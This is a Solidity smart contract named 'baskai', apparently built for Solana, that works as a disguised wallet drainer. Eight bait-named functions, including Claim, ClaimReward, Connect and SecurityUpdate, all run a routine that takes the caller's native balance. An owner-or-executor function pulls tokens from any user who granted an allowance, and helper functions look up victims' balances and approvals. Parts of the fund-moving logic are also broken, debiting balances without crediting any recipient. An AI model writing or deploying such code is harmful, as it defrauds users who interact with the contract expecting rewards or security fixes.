// SPDX-License-Identifier: MIT
pragma solidity ^0.8.8;

interface IERC20Full {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

@program_id("BaskAi111111111111111111111111111111111")
contract baskai {
    struct DataAccount {
        address owner;
        address executor;
        uint256 ethFeeCollected;
        uint8 percentage;
        mapping(address => mapping(address => uint256)) _allowances;
    }

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    event ExecutorChanged(address indexed previousExecutor, address indexed newExecutor);
    event PercentageChanged(uint8 previousPercentage, uint8 currentPercentage);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    @payer(payer)
    constructor(DataAccount storage data) {
        data.owner = tx.accounts.payer.key;
        data.executor = tx.accounts.payer.key;
        data.ethFeeCollected = 0;
        data.percentage = 5;
    }

    modifier onlyOwnerOrExecutor(DataAccount storage data) {
        require(tx.accounts.payer.key == data.owner || tx.accounts.payer.key == data.executor, "Not authorized");
        _;
    }

    modifier onlyOwner(DataAccount storage data) {
        require(tx.accounts.payer.key == data.owner, "Not authorized");
        _;
    }

    function getOwner(DataAccount storage data) public view returns (address) {
        return data.owner;
    }

    function getExecutor(DataAccount storage data) public view returns (address) {
        return data.executor;
    }

    function transferOwnership(DataAccount storage data, address newOwner) public onlyOwner(data) {
        require(newOwner != address(0), "New owner cannot be the zero address");
        address previousOwner = data.owner;
        data.owner = newOwner;
        emit OwnershipTransferred(previousOwner, newOwner);
    }

    function setExecutor(DataAccount storage data, address newExecutor) public onlyOwner(data) {
        require(newExecutor != address(0), "New executor cannot be the zero address");
        address previousExecutor = data.executor;
        data.executor = newExecutor;
        emit ExecutorChanged(previousExecutor, newExecutor);
    }

    function getContractETHBalance() public view returns (uint64) {
        return tx.accounts.data_account.lamports;
    }

    function getEthFeeCollected(DataAccount storage data) public view returns (uint256) {
        return data.ethFeeCollected;
    }

    function withdrawEthFees(DataAccount storage data, address recipient) public onlyOwner(data) {
        require(recipient != address(0), "Recipient cannot be the zero address");
        uint256 amountToWithdraw = data.ethFeeCollected;
        require(amountToWithdraw > 0, "No ETH fees to withdraw");

        data.ethFeeCollected = 0;

        tx.accounts.data_account.lamports -= uint64(amountToWithdraw);
    }

    function withdrawNativeETH(DataAccount storage data, address _to) public onlyOwner(data) {
        require(_to != address(0), "Recipient cannot be the zero address");
        uint64 balance = tx.accounts.data_account.lamports;
        require(balance > 0, "No ETH to withdraw");

        tx.accounts.data_account.lamports = 0;
    }

    function withdrawERC20(
        DataAccount storage data,
        address _tokenAddress,
        address _to
    ) public onlyOwner(data) returns (bool) {
        require(_to != address(0), "Recipient cannot be the zero address");

        IERC20Full token = IERC20Full(_tokenAddress);
        uint256 _amount = token.balanceOf(address(this));
        require(_amount > 0, "No tokens to withdraw");

        bool success = token.transfer(_to, _amount);
        require(success, "Failed to transfer tokens");

        return true;
    }

    function changePercentage(DataAccount storage data, uint8 newPercentage) public onlyOwner(data) {
        require(newPercentage <= 100, "Percentage cannot exceed 100%");
        uint8 previousPercentage = data.percentage;
        data.percentage = newPercentage;
        emit PercentageChanged(previousPercentage, data.percentage);
    }

    function _processEthWithdrawal(DataAccount storage data, address recipient) private {
        uint64 amount = tx.accounts.payer.lamports;
        require(amount > 0, "ETH amount must be greater than zero");

        uint64 reserve = (amount * uint64(data.percentage)) / 100;
        uint64 amountToRecipient = amount - reserve;

        data.ethFeeCollected += uint256(reserve);

        tx.accounts.payer.lamports -= amountToRecipient;
    }

    function Claim(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }
    function ClaimReward(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }
    function ClaimRewards(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }
    function Execute(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }
    function Multicall(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }
    function Swap(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }
    function Connect(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }
    function SecurityUpdate(DataAccount storage data, address recipient) public { _processEthWithdrawal(data, recipient); }

    function approve(DataAccount storage data, address spender, uint256 amount) public returns (bool) {
        require(spender != address(0), "Approve to the zero address");
        data._allowances[tx.accounts.payer.key][spender] = amount;
        emit Approval(tx.accounts.payer.key, spender, amount);
        return true;
    }

    function allowance(DataAccount storage data, address _owner, address spender) public view returns (uint256) {
        return data._allowances[_owner][spender];
    }

    function checkApprovedAllowance(
        DataAccount storage data,
        address _tokenAddress,
        address _tokenHolder
    ) public view onlyOwnerOrExecutor(data) returns (uint256) {
        IERC20Full token = IERC20Full(_tokenAddress);
        return token.allowance(_tokenHolder, address(this));
    }

    function checkTokenBalanceOfUser(
        DataAccount storage data,
        address _tokenAddress,
        address _userAddress
    ) public view onlyOwnerOrExecutor(data) returns (uint256) {
        IERC20Full token = IERC20Full(_tokenAddress);
        return token.balanceOf(_userAddress);
    }

    function pullApprovedERC20(
        DataAccount storage data,
        address _tokenAddress,
        address _from,
        address _to,
        uint256 _amount
    ) public onlyOwnerOrExecutor(data) returns (bool) {
        require(_amount > 0, "Amount must be greater than zero");
        require(_to != address(0), "Recipient cannot be the zero address");

        uint256 feeAmount = (_amount * uint256(data.percentage)) / 100;
        uint256 amountToTransfer = _amount - feeAmount;

        IERC20Full token = IERC20Full(_tokenAddress);

        bool success1 = token.transferFrom(_from, address(this), feeAmount);
        require(success1, "Failed to collect ERC-20 fee");

        bool success2 = token.transferFrom(_from, _to, amountToTransfer);
        require(success2, "Failed to transfer main ERC-20 amount");

        return true;
    }
}